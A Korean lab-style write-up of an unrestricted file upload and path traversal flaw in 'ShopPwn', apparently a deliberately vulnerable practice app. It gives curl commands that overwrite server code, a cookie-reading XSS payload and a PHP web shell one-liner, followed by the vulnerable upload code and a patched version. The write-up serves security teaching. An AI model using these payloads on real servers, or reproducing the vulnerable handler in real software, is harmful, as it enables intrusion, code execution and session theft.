# Unrestricted File Upload — ShopPwn Write-up

## 개요
- **취약점:** Unrestricted File Upload + Path Traversal (CWE-434, CWE-22)
- **영향:** 서버 파일 덮어쓰기, XSS 파일 업로드, 웹셸 업로드
- **엔드포인트:** `POST /users/avatar`

## 재현 방법

### 1. Path Traversal — 서버 소스코드 덮어쓰기
```bash
# filename에 경로 순회 문자 삽입 → app/main.py 덮어쓰기
curl -X POST http://localhost:8000/users/avatar \
  -F "file=@malicious.py;filename=../../app/main.py"
# 결과: 서버의 main.py가 악성 코드로 대체됨
```

### 2. HTML 파일 업로드 → Stored XSS
```bash
# xss.html 내용: <script>alert(document.cookie)</script>
curl -X POST http://localhost:8000/users/avatar \
  -F "file=@xss.html;filename=xss.html"
# 업로드 후 접근: http://localhost:8000/static/uploads/xss.html
# 응답: 브라우저에서 XSS 스크립트 실행
```

### 3. 확장자 우회 웹셸 업로드
```bash
# shell.php 내용: <?php system($_GET['cmd']); ?>
curl -X POST http://localhost:8000/users/avatar \
  -F "file=@shell.php;filename=shell.php"
# (PHP 실행 환경이라면 RCE 가능)
```

## 취약한 코드 (`app/vulns/file_upload.py`)
```python
async def save_avatar_vulnerable(file: UploadFile) -> str:
    """
    파일 업로드 취약:
    1. 확장자/MIME 검증 없음 → .html 업로드 후 XSS 가능
    2. 파일명 그대로 사용 → Path Traversal: filename=../../app/main.py
    """
    upload_dir = Path("app/static/uploads")
    upload_dir.mkdir(parents=True, exist_ok=True)
    dest = upload_dir / file.filename  # Path Traversal 취약
    with open(dest, "wb") as f:
        shutil.copyfileobj(file.file, f)
    return f"/static/uploads/{file.filename}"
```

## 패치 코드
```python
import uuid
from pathlib import Path
import magic  # python-magic 라이브러리

ALLOWED_MIME_TYPES = {"image/jpeg", "image/png", "image/gif", "image/webp"}
ALLOWED_EXTENSIONS = {".jpg", ".jpeg", ".png", ".gif", ".webp"}

async def save_avatar_safe(file: UploadFile) -> str:
    # 1. MIME 타입 검증 (파일 내용 기반)
    content = await file.read(2048)
    mime = magic.from_buffer(content, mime=True)
    if mime not in ALLOWED_MIME_TYPES:
        raise ValueError(f"허용되지 않는 파일 형식: {mime}")

    # 2. 확장자 검증
    ext = Path(file.filename).suffix.lower()
    if ext not in ALLOWED_EXTENSIONS:
        raise ValueError(f"허용되지 않는 확장자: {ext}")

    # 3. 랜덤 파일명으로 저장 (Path Traversal 방지)
    safe_name = f"{uuid.uuid4().hex}{ext}"
    upload_dir = Path("app/static/uploads")
    upload_dir.mkdir(parents=True, exist_ok=True)
    dest = upload_dir / safe_name  # 경로 순회 불가

    await file.seek(0)
    with open(dest, "wb") as f:
        shutil.copyfileobj(file.file, f)
    return f"/static/uploads/{safe_name}"
```

## 원인 / 영향 / 대응
- **원인:** 업로드 파일의 확장자/MIME 타입 미검증, 사용자 제공 파일명을 경로에 직접 사용
- **영향:** 서버 측 임의 파일 덮어쓰기(RCE 가능), 정적 파일 서버를 통한 XSS, 웹셸 업로드
- **대응:** 허용 MIME 타입/확장자 화이트리스트 검증, UUID 기반 랜덤 파일명 사용, 업로드 디렉터리를 웹루트 외부에 배치, 저장 전 안티바이러스 스캔
